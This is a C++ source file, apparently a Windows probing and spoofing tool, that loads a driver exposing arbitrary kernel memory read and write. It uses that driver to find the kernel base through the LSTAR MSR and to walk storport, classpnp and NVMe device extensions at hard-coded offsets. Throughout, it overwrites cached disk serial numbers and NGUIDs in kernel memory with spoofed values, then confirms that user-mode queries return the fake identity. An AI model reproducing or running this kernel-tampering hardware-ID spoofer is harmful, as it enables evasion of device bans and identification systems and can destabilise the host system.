        if (IsKernelVa(drv)) {
            uint8_t drb[0x80];
            if (KRead(dev, drv, drb, sizeof(drb))) {
                drvStart = *(uint64_t*)(drb + 0x18);
                uint16_t nl = *(uint16_t*)(drb + 0x38); uint64_t nb = *(uint64_t*)(drb + 0x40);
                wchar_t wn[64] = {};
                if (nl > 0 && nl <= 120 && IsKernelVa(nb) && KRead(dev, nb, wn, nl)) { std::string s = W2U(wn); strncpy(drvName, s.c_str(), sizeof(drvName) - 1); }
            }
        }
        Log("LOWER %s devobj=0x%llX driver='%s' start=0x%llX ext=0x%llX attached=0x%llX", label, (unsigned long long)devObj, drvName, (unsigned long long)drvStart, (unsigned long long)ext, (unsigned long long)att);
        if (!IsKernelVa(ext)) return false;
        const uint32_t EL = 0x8000;
        std::vector<uint8_t> eb(EL, 0);
        if (!KRead(dev, ext, eb.data(), EL)) { Log("LOWER %s KRead ext 0x%llX failed", label, (unsigned long long)ext); return false; }
        MatchPtrsToHits(dev, label, eb);
        { uint32_t t0 = *(const uint32_t*)eb.data(); Log("UNITEXT-HEAD %s ext=0x%llX dword0=0x%08X head16=[%s] +0x10=0x%llX +0x18=0x%llX +0x28=0x%llX", label, (unsigned long long)ext, t0, Hex(eb.data(), 16).c_str(), (unsigned long long)*(const uint64_t*)(eb.data() + 0x10), (unsigned long long)*(const uint64_t*)(eb.data() + 0x18), (unsigned long long)*(const uint64_t*)(eb.data() + 0x28)); }
        bool p0 = false;
        if (*(const uint32_t*)eb.data() == 0x4E564E4D) HandleNvmeNamespaceObj(dev, h, ext, "pdo-ext-tag", serial, spoof, p0);
        if (*(const uint32_t*)eb.data() == 0x4E564144) {
            uint64_t ctrl = 0;
            if (KRead64(dev, ext + 0x470, ctrl) && IsPoolVa(ctrl)) HandleNvmeController(dev, h, ctrl, serial, spoof, p0);
        }
        if (p0) Log("UNITEXT-HEAD %s: tagged extension handled at PDO ext", label);
        // _RAID_UNIT_EXTENSION +0x0DE8 = IdentifyNamespaceData (NVME_IDENTIFY_NAMESPACE_DATA*)
        // StorBuildNVMeSerialNumber reads NGUID at [IdentifyNamespaceData+0x68] (16 B) / EUI64 at +0x78.
        if (IsKernelVa(ext)) {
            uint64_t insVa = 0;
            if (KRead64(dev, ext + 0xDE8, insVa)) {
                Log("UNIT-IDENTNS %s ext+0xDE8=0x%llX", label, (unsigned long long)insVa);
                if (IsPoolVa(insVa)) {
                    std::vector<uint8_t> idb(0x1000, 0);
                    if (KRead(dev, insVa, idb.data(), (uint32_t)idb.size())) {
                        Log("UNIT-IDENTNS head64=[%s]", Hex(idb.data(), 64).c_str());
                        Log("UNIT-IDENTNS NGUID@+0x68=[%s] EUI64@+0x78=[%s]", Hex(idb.data() + 0x68, 16).c_str(), Hex(idb.data() + 0x78, 8).c_str());
                        uint8_t ng[16], ngS[16];
                        if (ParseNguidSerial(serial, ng) && ParseNguidSerial(spoof, ngS)) {
                            if (memcmp(idb.data() + 0x68, ng, 16) == 0) {
                                bool w = KWrite(dev, insVa + 0x68, ngS, 16);
                                std::string after; bool qok = SerialQuery(h, after);
                                bool good = qok && after == spoof;
                                Log("UNIT-IDENTNS PATCH NGUID@+0x68 va=0x%llX write=%d requery='%s' => %s", (unsigned long long)(insVa + 0x68), w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                                if (good) p0 = true; else KWrite(dev, insVa + 0x68, ng, 16);
                            } else {
                                Log("UNIT-IDENTNS NGUID@+0x68 mismatch: want %02x%02x%02x%02x got %02x%02x%02x%02x", ng[0], ng[1], ng[2], ng[3], idb[0x68], idb[0x69], idb[0x6a], idb[0x6b]);
                            }
                        }
                    }
                }
            }
        }
        // distinctive strings from the STORAGE_DEVICE_DESCRIPTOR
        auto report = [&](const std::string& pat, const char* what, size_t nv) -> std::vector<size_t> {
            if (pat.size() < 3) return {};
            auto hits = FindAll(eb, pat);
            Log("LOWER %s search %s '%s' in ext 0x%X -> hits=%u", label, what, pat.c_str(), EL, (unsigned)hits.size());
            for (size_t hh : hits) {
                size_t lo = hh > 0x30 ? hh - 0x30 : 0; size_t hi = (hh + pat.size() + 0x40 < EL) ? hh + pat.size() + 0x40 : EL;
                LogF("LOWER[%s %s hit +0x%llX] %s", label, what, (unsigned long long)hh, Hex(&eb[lo], hi - lo).c_str());
            }
            (void)nv; return hits;
        };
        std::string prodT = TrimSpaces(dProduct), vendT = TrimSpaces(dVendor), revT = TrimSpaces(dRev);
        auto ph = report(prodT, "product", 0);
        report(vendT, "vendor", 0);
        report(revT, "rev", 0);
        // _RAID_UNIT_EXTENSION.Identity (at +0x70, _STOR_IDENTITY):
        //   +0x70 InquiryData (_INQUIRYDATA*), +0x78 SerialNumber (_STRING: Length u16, MaxLength u16), +0x80 Buffer ptr
        // RaUnitStorageQueryDevicePropertyIoctl -> RaGetUnitStorageDeviceProperty copies Length bytes from Buffer
        // into STORAGE_DEVICE_DESCRIPTOR.SerialNumberOffset (0x8B) and trims trailing spaces/NULs.
        if (IsKernelVa(ext)) {
            uint16_t slen = 0; uint64_t sbuf = 0, iq = 0;
            KRead64(dev, ext + 0x70, iq);
            KRead(dev, ext + 0x78, &slen, 2);
            KRead64(dev, ext + 0x80, sbuf);
            Log("UNIT-IDENT %s InquiryData(+0x70)=0x%llX SerialNumber.Length(+0x78)=0x%X Buffer(+0x80)=0x%llX", label, (unsigned long long)iq, slen, (unsigned long long)sbuf);
            if (slen > 0 && slen < 0x200 && IsPoolVa(sbuf)) {
                std::vector<uint8_t> sb(slen + 1, 0);
                if (KRead(dev, sbuf, sb.data(), slen)) {
                    std::string cur((const char*)sb.data(), slen);
                    std::string trim = cur; while (!trim.empty() && (trim.back() == ' ' || trim.back() == '\0')) trim.pop_back();
                    Log("UNIT-IDENT SerialNumber.Buffer='%s' trimmed='%s' matches_query=%d", cur.c_str(), trim.c_str(), trim == serial ? 1 : 0);
                    if (trim == serial) {
                        std::string sp = SpoofSameLen(serial);
                        bool w = KWrite(dev, sbuf, sp.data(), slen);
                        std::string after; bool qok = SerialQuery(h, after);
                        bool good = qok && after == sp;
                        Log("UNIT-IDENT PATCH SerialNumber.Buffer va=0x%llX -> '%s' write=%d requery='%s' => %s", (unsigned long long)sbuf, sp.c_str(), w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                        if (good) p0 = true; else KWrite(dev, sbuf, cur.data(), slen);
                    }
                }
            }
        }

                bool patched = p0;
        // NVMe Identify Controller: SN[20] at 0x04, MN[40] at 0x18 (MN - SN = 0x14)
        for (size_t hh : ph) {
            if (hh >= 0x14) {
                std::string cand((const char*)eb.data() + hh - 0x14, 20);
                std::string tc = TrimSpaces(cand);
                Log("LOWER %s NVMe-SN candidate @ext+0x%llX raw='%s' trimmed='%s' match=%d", label, (unsigned long long)(hh - 0x14), cand.c_str(), tc.c_str(), tc == serial ? 1 : 0);
                if (tc == serial && tc == TrimSpaces(cand)) {
                    std::string rep = spoof; rep.resize(20, ' ');
                    bool w = KWrite(dev, ext + hh - 0x14, rep.data(), 20);
                    std::string back(20, 0); KRead(dev, ext + hh - 0x14, &back[0], 20);
                    Log("LOWER %s PATCH NVMe SN ext+0x%llX -> '%s' write=%d readback='%s'", label, (unsigned long long)(hh - 0x14), rep.c_str(), w ? 1 : 0, TrimSpaces(back).c_str());
                    patched = true; break;
                }
            }
        }
        // Generic: cached serial string sits near the vendor/product strings (storvsc PDO ext e.g.:
        // vendor @+0xA8, product @+0xB1, serial @+0xF2 for '2'). Search windows around product hits.
        if (!patched && !ph.empty()) {
            std::string needle = serial; needle.push_back('\0');
            std::string rep = spoof; rep.push_back('\0');
            for (size_t hh : ph) {
                size_t lo = hh > 0x400 ? hh - 0x400 : 0;
                size_t hi = (hh + 0x400 < EL) ? hh + 0x400 : EL;
                for (size_t k = lo; k + needle.size() <= hi; k++) {
                    if (eb[k] == (uint8_t)serial[0] && memcmp(&eb[k], needle.data(), needle.size()) == 0) {
                        if (k >= hh && k < hh + prodT.size() + 1) continue; // the product string itself
                        Log("LOWER %s serial-string candidate ext+0x%llX ('%s') ctx=[%s]", label, (unsigned long long)k, serial.c_str(), Hex(&eb[k > 0x18 ? k - 0x18 : 0], 0x40).c_str());
                        bool w = KWrite(dev, ext + k, rep.data(), (uint32_t)rep.size());
                        std::string after; bool qok = SerialQuery(h, after);
                        bool good = qok && after == spoof;
                        Log("LOWER %s PATCH-SER ext+0x%llX -> '%s' write=%d requery='%s' => %s", label, (unsigned long long)k, spoof.c_str(), w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                        if (good) { patched = true; break; }
                        KWrite(dev, ext + k, serial.data(), (uint32_t)serial.size());
                    }
                }
                if (patched) break;
            }
            if (!patched) Log("LOWER %s: serial string near product not found or not the query source (product hits=%u)", label, (unsigned)ph.size());
        }
        // NVMe profile: serial looks like a formatted 16-byte NGUID (e.g. "D0CC_5545_94BF_426C_BE14_893A_BB3F_7301.").
        // storport formats the descriptor from raw NGUID bytes at query time -> find + patch the raw 16 bytes.
        if (!patched && serial.size() == 40 && serial[4] == '_' && serial.back() == '.') {
            auto parseHex16 = [](const std::string& str, uint8_t out[16]) -> bool {
                std::string hx;
                for (char c : str) if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) hx += c;
                if (hx.size() != 32) return false;
                auto hv = [](char c) -> int { if (c <= '9') return c - '0'; c = (char)toupper(c); return c - 'A' + 10; };
                for (int i = 0; i < 16; i++) out[i] = (uint8_t)((hv(hx[i * 2]) << 4) | hv(hx[i * 2 + 1]));
                return true;
            };
            uint8_t ng[16], ngSpoof[16];
            if (parseHex16(serial, ng) && parseHex16(spoof, ngSpoof)) {
                Log("LOWER %s NGUID raw bytes=%02x%02x%02x%02x...%02x%02x", label, ng[0], ng[1], ng[2], ng[3], ng[14], ng[15]);
                auto tryPatch = [&](const uint8_t* hay, size_t n, uint64_t hayVa, const char* where) -> bool {
                    for (size_t k = 0; k + 16 <= n; k++) {
                        if (memcmp(hay + k, ng, 16) == 0) {
                            Log("LOWER %s NGUID hit %s+0x%llX", label, where, (unsigned long long)k);
                            bool w = KWrite(dev, hayVa + k, ngSpoof, 16);
                            std::string after; bool qok = SerialQuery(h, after);
                            bool good = qok && after == spoof;
                            Log("LOWER %s PATCH-NGUID %s+0x%llX write=%d requery='%s' => %s", label, where, (unsigned long long)k, w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                            if (good) return true;
                            KWrite(dev, hayVa + k, ng, 16);
                        }
                    }
                    return false;
                };
                if (tryPatch(eb.data(), eb.size(), ext, "ext")) patched = true;
                if (!patched) {
                    int checked = 0;
                    for (size_t q = 0; q + 8 <= eb.size() && checked < 250 && !patched; q += 8) {
                        uint64_t v = *(const uint64_t*)(eb.data() + q);
                        if (v < 0xFFFF800000000000ULL || v >= 0xFFFFF00000000000ULL || (v & 7)) continue;
                        if (KGetPa(dev, v) == 0) continue;
                        checked++;
                        uint8_t pb[0x400];
                        if (!KRead(dev, v, pb, sizeof(pb))) continue;
                        if (tryPatch(pb, sizeof(pb), v, "pool")) patched = true;
                    }
                    Log("LOWER %s NGUID pointer-follow: checked=%d", label, checked);
                }
            }
        }
        // storport per-LUN NVMe path (storport.pdb symbols):
        //   _RAID_UNIT_EXTENSION (+0x10 UnitExtension) -> _NVME_NAMESPACE_EXTENSION
        //     +0x10 NvmeController, +0xA0 DeviceGuid, +0xB0 IdentifyNamespaceData, +0xB8 IdentifyNamespaceDescriptor
        //   StorBuildNVMeSerialNumber -> StorSerialNumberFromNvmeId reads NGUID at IdentifyNamespaceData+0x68 (16 B)
        //   (or EUI64 at +0x78, 8 B) and formats "XXXX_XXXX_..._XXXX."
        if (!patched) {
            uint64_t uext = 0;
            if (IsKernelVa(ext)) { KRead64(dev, ext + 0x10, uext); Log("LOWER %s UnitExtension(+0x10)=0x%llX", label, (unsigned long long)uext); }
            if (IsKernelVa(uext)) {
                uint8_t nb[0x2C0] = {};
                if (KRead(dev, uext, nb, sizeof(nb))) {
                    uint64_t ctl = *(uint64_t*)(nb + 0x10), ins = *(uint64_t*)(nb + 0xB0), insd = *(uint64_t*)(nb + 0xB8);
                    Log("UNITEXT %s +0x10 NvmeController=0x%llX +0xB0 IdentifyNamespaceData=0x%llX +0xB8 IdentifyNamespaceDescriptor=0x%llX guid=%08x-%04x-%04x",
                        label, (unsigned long long)ctl, (unsigned long long)ins, (unsigned long long)insd,
                        *(uint32_t*)(nb + 0xA0), *(uint16_t*)(nb + 0xA4), *(uint16_t*)(nb + 0xA6));
                    if (IsKernelVa(ins)) {
                        std::vector<uint8_t> idb(0x1000, 0);
                        if (KRead(dev, ins, idb.data(), (uint32_t)idb.size())) {
                            Log("IDENTNS %s va=0x%llX head64=[%s]", label, (unsigned long long)ins, Hex(idb.data(), 64).c_str());
                            Log("IDENTNS %s NGUID@+0x68=[%s] EUI64@+0x78=[%s]", label, Hex(idb.data() + 0x68, 16).c_str(), Hex(idb.data() + 0x78, 8).c_str());
                            uint8_t ng3[16], ngS3[16];
                            if (ParseNguidSerial(serial, ng3) && ParseNguidSerial(spoof, ngS3)) {
                                if (memcmp(idb.data() + 0x68, ng3, 16) == 0) {
                                    Log("IDENTNS %s NGUID matches serial at +0x68 => patching", label);
                                    bool w = KWrite(dev, ins + 0x68, ngS3, 16);
                                    std::string after; bool qok = SerialQuery(h, after);
                                    bool good = qok && after == spoof;
                                    Log("IDENTNS %s PATCH +0x68 write=%d requery='%s' => %s", label, w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                                    if (good) patched = true; else KWrite(dev, ins + 0x68, ng3, 16);
                                } else {
                                    Log("IDENTNS %s: NGUID@+0x68 mismatch (want %02x%02x%02x%02x... got %02x%02x%02x%02x...)", label, ng3[0], ng3[1], ng3[2], ng3[3], idb[0x68], idb[0x69], idb[0x6a], idb[0x6b]);
                                }
                            }
                        }
                    }
                }
            }
        }
        if (!patched) ScanPtrsForNvme(dev, h, eb, 0xE40, "unitext", serial, spoof, patched);
        // Walk every DEVICE_OBJECT of the lower driver (DRIVER_OBJECT.DeviceObject -> NextDevice) and search
        // each DeviceExtension for the serial (ASCII) or raw NGUID bytes (all byte orders). The miniport's
        // adapter device often holds the Identify Controller copy (SN + NGUID) that the query path rebuilds from.
        if (!patched) {
            uint64_t drvObj = *(uint64_t*)(dobj + 0x08);
            uint8_t ng2[16] = {}, ngSpoof2[16] = {}; bool haveNg = false;
            if (serial.size() == 40 && serial[4] == '_' && serial.back() == '.') {
                auto ph16 = [](const std::string& str, uint8_t out[16]) -> bool {
                    std::string hx; for (char c : str) if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')) hx += c;
                    if (hx.size() != 32) return false;
                    auto hv = [](char c) -> int { if (c <= '9') return c - '0'; c = (char)toupper(c); return c - 'A' + 10; };
                    for (int i = 0; i < 16; i++) out[i] = (uint8_t)((hv(hx[i * 2]) << 4) | hv(hx[i * 2 + 1]));
                    return true;
                };
                haveNg = ph16(serial, ng2) && ph16(spoof, ngSpoof2);
            }
            uint64_t cur = 0; uint8_t drb[0x40];
            if (IsKernelVa(drvObj) && KRead(dev, drvObj, drb, sizeof(drb))) cur = *(uint64_t*)(drb + 0x08);
            for (int di = 0; di < 12 && IsKernelVa(cur) && !patched; di++) {
                uint8_t d2[0x60];
                if (!KRead(dev, cur, d2, sizeof(d2))) break;
                uint64_t next = *(uint64_t*)(d2 + 0x10), ext2 = *(uint64_t*)(d2 + 0x40);
                uint16_t t2 = *(uint16_t*)(d2 + 0), sz2 = *(uint16_t*)(d2 + 2); uint32_t dt2 = *(uint32_t*)(d2 + 0x48);
                {
                    uint64_t drv2 = *(const uint64_t*)(d2 + 0x08);
                    wchar_t dn2[64] = {}; uint64_t firstDev = 0;
                    if (IsKernelVa(drv2)) {
                        uint8_t db2[0x50] = {};
                        if (KRead(dev, drv2, db2, sizeof(db2))) {
                            uint16_t nl2 = *(const uint16_t*)(db2 + 0x38); uint64_t nb2 = *(const uint64_t*)(db2 + 0x40);
                            firstDev = *(const uint64_t*)(db2 + 0x08);
                            if (nl2 > 0 && nl2 <= 120 && IsKernelVa(nb2)) KRead(dev, nb2, dn2, nl2);
                        }
                    }
                    Log("DRVDEV %s[%d] devobj=0x%llX type=%u size=0x%X devType=0x%X ext=0x%llX driverObj=0x%llX drvName='%s'", label, di, (unsigned long long)cur, t2, sz2, dt2, (unsigned long long)ext2, (unsigned long long)drv2, W2U(dn2).c_str());
                    // if this device belongs to a different driver object than the one being walked, walk that list too (once)
                    static std::vector<uint64_t> seenDrv;
                    if (IsKernelVa(drv2) && drv2 != drvObj && std::find(seenDrv.begin(), seenDrv.end(), drv2) == seenDrv.end()) {
                        seenDrv.push_back(drv2);
                        Log("DRVWALK2 %s: secondary driver object 0x%llX name='%s' firstDevice=0x%llX", label, (unsigned long long)drv2, W2U(dn2).c_str(), (unsigned long long)firstDev);
                        uint64_t c2 = firstDev;
                        for (int k2 = 0; k2 < 10 && IsKernelVa(c2) && !patched; k2++) {
                            uint8_t x2[0x60] = {};
                            if (!KRead(dev, c2, x2, sizeof(x2))) break;
                            uint16_t xt = *(const uint16_t*)(x2 + 0), xs = *(const uint16_t*)(x2 + 2); uint32_t xdt = *(const uint32_t*)(x2 + 0x48);
                            uint64_t xnext = *(const uint64_t*)(x2 + 0x10), xext = *(const uint64_t*)(x2 + 0x40);
                            uint32_t xtag = 0; uint8_t xh[16] = {};
                            if (IsKernelVa(xext) && KRead(dev, xext, xh, sizeof(xh))) xtag = *(const uint32_t*)xh;
                            Log("DRVDEV2 %s[%d] devobj=0x%llX type=%u size=0x%X devType=0x%X ext=0x%llX tag=0x%08X", label, k2, (unsigned long long)c2, xt, xs, xdt, (unsigned long long)xext, xtag);
                            if (xtag == 0x4E564144) {
                                uint64_t ctrl = 0;
                                if (KRead64(dev, xext + 0x470, ctrl) && IsPoolVa(ctrl)) HandleNvmeController(dev, h, ctrl, serial, spoof, patched);
                            } else if (xtag == 0x4E564E4D) {
                                HandleNvmeNamespaceObj(dev, h, xext, "drv2-ns", serial, spoof, patched);
                            }
                            c2 = xnext;
                        }
                    }
                }
                if (IsKernelVa(ext2) && !patched) {
                    uint8_t eh[16] = {};
                    if (KRead(dev, ext2, eh, sizeof(eh))) {
                        uint32_t tag0 = *(const uint32_t*)eh;
                        Log("DRVDEVEXT %s[%d] ext=0x%llX head16=[%s] dword0=0x%08X", label, di, (unsigned long long)ext2, Hex(eh, 16).c_str(), tag0);
                        if (tag0 == 0x4E564144) { // _NVME_ADAPTER_EXTENSION right at DeviceExtension
                            uint64_t ctrl = 0;
                            if (KRead64(dev, ext2 + 0x470, ctrl) && IsPoolVa(ctrl)) {
                                Log("NVMEADAPT-AT-EXT %s[%d] ext=0x%llX NVMeController(+0x470)=0x%llX -> controller walk", label, di, (unsigned long long)ext2, (unsigned long long)ctrl);
                                HandleNvmeController(dev, h, ctrl, serial, spoof, patched);
                            }
                        } else if (tag0 == 0x4E564E4D) {
                            HandleNvmeNamespaceObj(dev, h, ext2, "devobj-ext", serial, spoof, patched);
                        }
                    }
                }
                if (dt2 == 4 && IsKernelVa(ext2) && !patched) {
                    std::vector<uint8_t> aeb(0x4880, 0);
                    if (KRead(dev, ext2, aeb.data(), (uint32_t)aeb.size())) {
                        if (ProbeNvmeAdapterChain(dev, h, label, di, cur, ext2, aeb, serial, spoof)) patched = true;
                        if (!patched) ScanPtrsForNvme(dev, h, aeb, aeb.size(), "adaptext", serial, spoof, patched);
                    }
                }
                if (IsKernelVa(ext2)) {
                    std::vector<uint8_t> eb2(0x8000, 0);
                    if (KRead(dev, ext2, eb2.data(), 0x8000)) {
                        // 1) ASCII serial (+NUL)
                        std::string needle = serial; needle.push_back('\0');
                        std::string rep = spoof; rep.push_back('\0');
                        for (size_t k = 0; k + needle.size() <= eb2.size() && !patched; k++) {
                            if (eb2[k] == (uint8_t)serial[0] && memcmp(&eb2[k], needle.data(), needle.size()) == 0) {
                                Log("DRVDEV %s[%d] serial-ascii hit ext+0x%llX", label, di, (unsigned long long)k);
                                bool w = KWrite(dev, ext2 + k, rep.data(), (uint32_t)rep.size());
                                std::string after; bool qok = SerialQuery(h, after);
                                bool good = qok && after == spoof;
                                Log("DRVDEV %s[%d] PATCH-ASCII ext+0x%llX write=%d requery='%s' => %s", label, di, (unsigned long long)k, w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                                if (good) patched = true; else KWrite(dev, ext2 + k, serial.data(), (uint32_t)serial.size());
                            }
                        }
                        // 2) raw NGUID in 4 byte orders
                        if (!patched && haveNg) {
                            for (int ord = 0; ord < 4 && !patched; ord++) {
                                uint8_t a[16], b[16];
                                for (int i = 0; i < 16; i++) {
                                    int src = i;
                                    if (ord == 1) src = i ^ 1;                    // swap bytes in 16-bit words
                                    else if (ord == 2) src = i ^ 3;               // reverse each 32-bit dword
                                    else if (ord == 3) src = 15 - i;              // full reverse
                                    a[i] = ng2[src]; b[i] = ngSpoof2[src];
                                }
                                for (size_t k = 0; k + 16 <= eb2.size() && !patched; k++) {
                                    if (memcmp(&eb2[k], a, 16) == 0) {
                                        Log("DRVDEV %s[%d] NGUID hit ext+0x%llX order=%d", label, di, (unsigned long long)k, ord);
                                        bool w = KWrite(dev, ext2 + k, b, 16);
                                        std::string after; bool qok = SerialQuery(h, after);
                                        bool good = qok && after == spoof;
                                        Log("DRVDEV %s[%d] PATCH-NGUID ext+0x%llX order=%d write=%d requery='%s' => %s", label, di, (unsigned long long)k, ord, w ? 1 : 0, after.c_str(), good ? "PASS" : "FAIL");
                                        if (good) patched = true; else KWrite(dev, ext2 + k, a, 16);
                                    }
                                }
                            }
                        }
                    }
                }
                cur = next;
            }
        }
        if (!patched) {
            LogF("LOWER[%s dump 0x200] %s", label, Hex(eb.data(), 0x200).c_str());
        }
        return patched;
    };
    bool p = probeOne(lowerPdo, "pdo");
    // partmgr device (disk FDO AttachedDevice) already printed in DumpDeviceCtx; try attached chain of pdo too
    if (!p) {
        if (IsKernelVa(lowerPdo)) {
            uint8_t pdo[0x60];
            if (KRead(dev, lowerPdo, pdo, sizeof(pdo))) {
                uint64_t att = *(uint64_t*)(pdo + 0x18);
                if (IsKernelVa(att)) probeOne(att, "pdo.attached");
            }
        }
    }
    std::string after = DiskSerialProp(h);
    Log("DISK Drive%d VERIFY StorageQuery-after-lower serial='%s' expected='%s' => %s", i, after.c_str(), spoof.c_str(), after == spoof ? "PASS" : "FAIL");
}

static void StepDisk(HANDLE dev) {
    Log("--- DISK ---");
    for (int i = 0; i < 4; i++) {
        wchar_t path[64]; swprintf(path, 64, L"\\\\.\\PhysicalDrive%d", i);
        HANDLE h = CreateFileW(path, 0, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) { if (i < 2) Log("DISK Drive%d open failed err=%lu", i, GetLastError()); continue; }
        std::string serial = DiskSerialProp(h);
        Log("DISK Drive%d handle=0x%p serial='%s'", i, h, serial.c_str());
        if (serial.empty()) { Log("DISK Drive%d: StorageQuery exposes no serial on this VM image - skip", i); CloseHandle(h); continue; }
        { std::string sp = SpoofSameLen(serial); ScanStorportDataForNvme(dev, h, serial, sp); }
        uint64_t fobj = FindFileObject(h);
        Log("DISK Drive%d FILE_OBJECT=0x%llX", i, (unsigned long long)fobj);
        if (IsKernelVa(fobj)) {
            uint8_t fo[0x40];
            if (KRead(dev, fobj, fo, sizeof(fo))) {
                uint16_t ftype = *(uint16_t*)(fo + 0), fsize = *(uint16_t*)(fo + 2);
                uint64_t dobj = *(uint64_t*)(fo + 0x08);
                Log("DISK Drive%d FILE_OBJECT type=%u size=0x%X DeviceObject=0x%llX", i, ftype, fsize, (unsigned long long)dobj);
                DumpDeviceCtx(dev, dobj, 4);
                if (IsKernelVa(dobj)) {
                    uint8_t dobjRaw[0x60];
                    if (KRead(dev, dobj, dobjRaw, sizeof(dobjRaw))) {
                        uint64_t ext = *(uint64_t*)(dobjRaw + 0x40);
                        // classpnp _FUNCTIONAL_DEVICE_EXTENSION: +0x200 LowerPdo, +0x208 DeviceDescriptor, +0x210 AdapterDescriptor
                        uint64_t lowerPdo = 0, descPtr = 0, adapPtr = 0, privFdo = 0, miniportDesc = 0, addFdo = 0;
                        if (IsKernelVa(ext)) {
                            KRead64(dev, ext + 0x200, lowerPdo);
                            KRead64(dev, ext + 0x208, descPtr);
                            KRead64(dev, ext + 0x210, adapPtr);
                            KRead64(dev, ext + 0x478, privFdo);
                            KRead64(dev, ext + 0x488, miniportDesc);
                            KRead64(dev, ext + 0x490, addFdo);
                            Log("DISK Drive%d FDOEXT LowerPdo=0x%llX DeviceDescriptor=0x%llX AdapterDescriptor=0x%llX PrivateFdoData=0x%llX MiniportDescriptor=0x%llX AdditionalFdoData=0x%llX",
                                i, (unsigned long long)lowerPdo, (unsigned long long)descPtr, (unsigned long long)adapPtr,
                                (unsigned long long)privFdo, (unsigned long long)miniportDesc, (unsigned long long)addFdo);
                        }
                        std::string dVendor, dProduct, dRev;
                        if (IsKernelVa(descPtr)) {
                            uint8_t dh[0x28];
                            if (KRead(dev, descPtr, dh, sizeof(dh))) {
                                uint32_t dver = *(uint32_t*)(dh + 0x00), dsz = *(uint32_t*)(dh + 0x04), dser = *(uint32_t*)(dh + 0x18);
                                Log("DISK Drive%d DeviceDescriptor ver=0x%X size=%u serialOff=0x%X vendorOff=0x%X productOff=0x%X revOff=0x%X", i, dver, dsz, dser,
                                    *(uint32_t*)(dh + 0x0C), *(uint32_t*)(dh + 0x10), *(uint32_t*)(dh + 0x14));
                                if (dsz >= 0x28 && dsz <= 0x4000) {
                                    std::vector<uint8_t> db(dsz, 0);
                                    KRead(dev, descPtr, db.data(), dsz);
                                    auto strAt = [&](uint32_t off) -> std::string { return (off && off < dsz) ? std::string((const char*)db.data() + off) : std::string(); };
                                    dVendor = strAt(*(uint32_t*)(dh + 0x0C)); dProduct = strAt(*(uint32_t*)(dh + 0x10)); dRev = strAt(*(uint32_t*)(dh + 0x14));
                                    Log("DISK Drive%d DeviceDescriptor vendor='%s' product='%s' rev='%s' serial='%s' matches_query=%d", i, dVendor.c_str(), dProduct.c_str(), dRev.c_str(), strAt(dser).c_str(), strAt(dser) == serial ? 1 : 0);
                                    // patch FDO cached descriptor (kept for completeness; the user query path rebuilds it lower)
                                    if (dser && dser < dsz) {
                                        std::string spoof = SpoofSameLen(serial);
                                        std::vector<uint8_t> nb(spoof.begin(), spoof.end()); nb.push_back(0);
                                        bool w = KWrite(dev, descPtr + dser, nb.data(), (uint32_t)nb.size());
                                        uint8_t dh2[0x28]; KRead(dev, descPtr, dh2, sizeof(dh2)); uint32_t ser2 = *(uint32_t*)(dh2 + 0x18);
                                        char after2[128] = {};
                                        if (ser2 && ser2 < dsz) KRead(dev, descPtr + ser2, after2, (uint32_t)((spoof.size() + 1 < sizeof(after2)) ? spoof.size() + 1 : sizeof(after2) - 1));
                                        Log("DISK Drive%d FDO-DESC PATCH serialOff=0x%X -> '%s' write=%d kread_back='%s'", i, ser2, spoof.c_str(), w ? 1 : 0, after2);
                                    }
                                }
                            } else Log("DISK Drive%d KRead DeviceDescriptor failed", i);
                        }
                        ExploreLowerStack(dev, i, h, lowerPdo, serial, dVendor, dProduct, dRev);
                    }
                }
            } else Log("DISK Drive%d KRead FILE_OBJECT failed", i);
        }
        CloseHandle(h);
    }
}

int wmain(int argc, wchar_t** argv) {
    std::wstring drv, outFile, tag = L"s4", beacon;
    for (int i = 1; i < argc; i++) {
        std::wstring a = argv[i];
        auto val = [&](const wchar_t* key) -> std::wstring { std::wstring k = key; if (a.rfind(k, 0) == 0) return a.substr(k.size()); return L""; };
        std::wstring v;
        if (!(v = val(L"--driver=")).empty()) drv = v;
        else if (!(v = val(L"--beacon=")).empty()) g_beacon.assign(v.begin(), v.end());
        else if (!(v = val(L"--out=")).empty()) outFile = v;
        else if (!(v = val(L"--tag=")).empty()) tag = v;
    }
    if (!outFile.empty()) g_out = _wfopen(outFile.c_str(), L"wb");

    wchar_t user[256] = L"?"; DWORD usz = 256; GetUserNameW(user, &usz);
    Log("== s4probe tag=%ls user=%ls ==", tag.c_str(), user);
    if (!drv.empty() && !LoadDrv(drv)) { Log("driver load failed - abort"); if (g_out) fclose(g_out); return 1; }
    HANDLE dev = CreateFileW(L"\\\\.\\ETIO", GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
    if (dev == INVALID_HANDLE_VALUE) { Log("open ETIO failed err=%lu", GetLastError()); if (g_out) fclose(g_out); return 1; }

    LoadRamMap();
    uint64_t lstar = ReadMsr(dev, 0xC0000082);
    Log("LSTAR=0x%016llX", (unsigned long long)lstar);
    if (lstar < 0xFFFF800000000000ULL) { Log("LSTAR not canonical - abort"); CloseHandle(dev); if (g_out) fclose(g_out); return 1; }

    uint64_t kbase = lstar - 0x6B8C40ULL; // KiSystemCall64 RVA (ntkrnlmp.pdb 5758092EBD655D3C51206B589E9045AC1)
    uint8_t hdr[64] = {};
    bool hok = KRead(dev, kbase, hdr, sizeof(hdr));
    uint16_t mz = *(uint16_t*)(hdr);
    uint32_t lfanew = *(uint32_t*)(hdr + 0x3C);
    Log("NTBASE candidate=0x%016llX kread=%d mz=0x%04X ('%c%c') lfanew=0x%X", (unsigned long long)kbase, hok ? 1 : 0, mz, hdr[0], hdr[1], lfanew);
    if (!hok || mz != 0x5A4D) { Log("NTBASE: MZ signature mismatch - refusing kernel reads"); CloseHandle(dev); if (g_out) fclose(g_out); return 1; }
    uint32_t sizeOfImage = 0, ts = 0;
